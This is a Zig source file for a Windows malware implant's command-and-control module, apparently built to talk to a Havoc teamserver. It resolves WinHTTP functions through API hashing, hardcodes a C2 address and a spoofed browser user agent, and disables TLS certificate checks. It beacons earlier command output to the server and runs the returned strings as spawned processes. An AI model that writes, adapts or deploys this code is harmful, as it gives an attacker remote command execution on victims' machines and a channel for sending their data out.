const std = @import("std");
const common = @import("../common.zig");
const resolver = @import("../resolver.zig");
const defs = @import("../definitions/definitions.zig");
const tasking = @import("../core/tasking.zig");
const storage = @import("../storage/crypto.zig");
const havoc = @import("havoc.zig");
const dbg = common.dbg;

// C2 Configuration (Havoc Teamserver)
const C2_HOST = std.unicode.utf8ToUtf16LeStringLiteral("172.29.49.190");
const C2_PORT = 80;
const C2_PATH = std.unicode.utf8ToUtf16LeStringLiteral("/api/v1/checkin");
const USER_AGENT = u16_ua: {
    @setEvalBranchQuota(5000);
    break :u16_ua std.unicode.utf8ToUtf16LeStringLiteral("Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/96.0.4664.110 Safari/537.36");
};

pub fn sendHavocRequest(allocator: std.mem.Allocator, packet: []const u8) !?[]u8 {
    dbg("Sending Havoc request ({d} bytes) to port {d}...", .{packet.len, C2_PORT});

    // 1. Resolve APIs
    const pOpen: defs.WINHTTP.WIN_HTTP_OPEN = @ptrCast(resolver.resolveAPI(defs.HASHES.H_WINHTTP, defs.HASHES.H_WINHTTPOPEN) orelse return null);
    const pConnect: defs.WINHTTP.WIN_HTTP_CONNECT = @ptrCast(resolver.resolveAPI(defs.HASHES.H_WINHTTP, defs.HASHES.H_WINHTTPCONNECT) orelse return null);
    const pOpenReq: defs.WINHTTP.WIN_HTTP_OPEN_REQUEST = @ptrCast(resolver.resolveAPI(defs.HASHES.H_WINHTTP, defs.HASHES.H_WINHTTPOPENREQUEST) orelse return null);
    const pSendReq: defs.WINHTTP.WIN_HTTP_SEND_REQUEST = @ptrCast(resolver.resolveAPI(defs.HASHES.H_WINHTTP, defs.HASHES.H_WINHTTPSENDREQUEST) orelse return null);
    const pRecvRes: defs.WINHTTP.WIN_HTTP_RECEIVE_RESPONSE = @ptrCast(resolver.resolveAPI(defs.HASHES.H_WINHTTP, defs.HASHES.H_WINHTTPRECEIVERESPONSE) orelse return null);
    const pQueryData: defs.WINHTTP.WIN_HTTP_QUERY_DATA_AVAILABLE = @ptrCast(resolver.resolveAPI(defs.HASHES.H_WINHTTP, defs.HASHES.H_WINHTTPQUERYDATAAVAILABLE) orelse return null);
    const pReadData: defs.WINHTTP.WIN_HTTP_READ_DATA = @ptrCast(resolver.resolveAPI(defs.HASHES.H_WINHTTP, defs.HASHES.H_WINHTTPREADDATA) orelse return null);
    const pClose: defs.WINHTTP.WIN_HTTP_CLOSE_HANDLE = @ptrCast(resolver.resolveAPI(defs.HASHES.H_WINHTTP, defs.HASHES.H_WINHTTPCLOSEHANDLE) orelse return null);
    const pSetOption: defs.WINHTTP.WIN_HTTP_SET_OPTION = @ptrCast(resolver.resolveAPI(defs.HASHES.H_WINHTTP, defs.HASHES.additiveHash("WinHttpSetOption")) orelse return null);

    const hSession = pOpen(@ptrCast(USER_AGENT), defs.WINHTTP.WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, null, null, 0) orelse return null;
    defer _ = pClose(hSession);

    const hConnect = pConnect(hSession, @ptrCast(C2_HOST), C2_PORT, 0) orelse return null;
    defer _ = pClose(hConnect);

    // Havoc POST
    const method = std.unicode.utf8ToUtf16LeStringLiteral("POST");
    const hRequest = pOpenReq(hConnect, @ptrCast(method), @ptrCast(C2_PATH), null, null, null, 0) orelse return null;
    defer _ = pClose(hRequest);

    // Bỏ qua lỗi SSL
    var dwFlags: u32 = defs.WINHTTP.SECURITY_FLAG_IGNORE_ALL_CERT_ERRORS;
    _ = pSetOption(hRequest, defs.WINHTTP.WINHTTP_OPTION_SECURITY_FLAGS, &dwFlags, @sizeOf(u32));

    const headers = std.unicode.utf8ToUtf16LeStringLiteral("Content-Type: application/octet-stream\r\n");

    if (pSendReq(hRequest, @ptrCast(headers), @as(u32, @intCast(headers.len)), @ptrCast(packet.ptr), @as(u32, @intCast(packet.len)), @as(u32, @intCast(packet.len)), 0) == 0) {
        dbg("WinHttpSendRequest failed. Port might be closed or TLS error.", .{});
        return null;
    }

    if (pRecvRes(hRequest, null) == 0) return null;

    var response_data = std.ArrayList(u8).empty;
    errdefer response_data.deinit(allocator);

    var dwSize: u32 = 0;
    while (pQueryData(hRequest, &dwSize) != 0 and dwSize > 0) {
        const buffer = try allocator.alloc(u8, dwSize);
        defer allocator.free(buffer);
        var dwDownloaded: u32 = 0;
        if (pReadData(hRequest, @ptrCast(buffer.ptr), dwSize, &dwDownloaded) != 0) {
            try response_data.appendSlice(allocator, buffer[0..dwDownloaded]);
        }
        if (dwDownloaded == 0) break;
    }

    return if (response_data.items.len > 0) try response_data.toOwnedSlice(allocator) else null;
}

pub fn FetchTask(allocator: std.mem.Allocator) !?[]tasking.TaskPacket {
    dbg("Checking in with Havoc C2...", .{});

    const HavocRequest = struct {
        task: []const u8,
        data: []const u8,
    };

    var req_buf: [34816]u8 = undefined; // 32KB output + padding
    var req_w = std.Io.Writer.fixed(&req_buf);
    try std.json.Stringify.value(HavocRequest{ .task = "gettask", .data = havoc.task_output_buffer[0..havoc.task_output_len] }, .{}, &req_w);
    const req_json = req_w.buffered();

    // Clear buffer
    havoc.task_output_len = 0;

    var final_packet = std.ArrayList(u8).empty;
    defer final_packet.deinit(allocator);

    const total_size: u32 = @as(u32, @intCast(req_json.len + 12));
    var size_bytes: [4]u8 = undefined;
    std.mem.writeInt(u32, &size_bytes, total_size, .big);

    try final_packet.appendSlice(allocator, &size_bytes);
    try final_packet.appendSlice(allocator, "AAAA");
    try final_packet.appendSlice(allocator, &havoc.registered_agent_id_str);
    try final_packet.appendSlice(allocator, req_json);

    const response = try sendHavocRequest(allocator, final_packet.items);
    if (response) |res| {
        defer allocator.free(res);
        if (res.len == 0) return null;

        dbg("Received task data from C2 (Size: {d})", .{res.len});

        var parsed_tasks = std.ArrayList(tasking.TaskPacket).empty;
        errdefer parsed_tasks.deinit(allocator);

        if (res.len > 4) {
            const separator = res[0..4];
            var iter = std.mem.splitSequence(u8, res, separator);
            while (iter.next()) |cmd| {
                if (cmd.len > 0) {
                    const stripped_cmd = std.mem.trim(u8, cmd, "\x00");
                    if (stripped_cmd.len == 0) continue;

                    const args = try allocator.dupe(u8, stripped_cmd);

                    if (std.mem.eql(u8, stripped_cmd, "goodbye")) {
                        try parsed_tasks.append(allocator, .{ .task_id = .SYS_DIE, .args = args });
                    } else {
                        try parsed_tasks.append(allocator, .{ .task_id = .PROC_SPAWN, .args = args });
                    }
                }
            }
        }

        if (parsed_tasks.items.len > 0) {
            return try parsed_tasks.toOwnedSlice(allocator);
        } else {
            parsed_tasks.deinit(allocator);
            return null;
        }
    }

    return null;
}
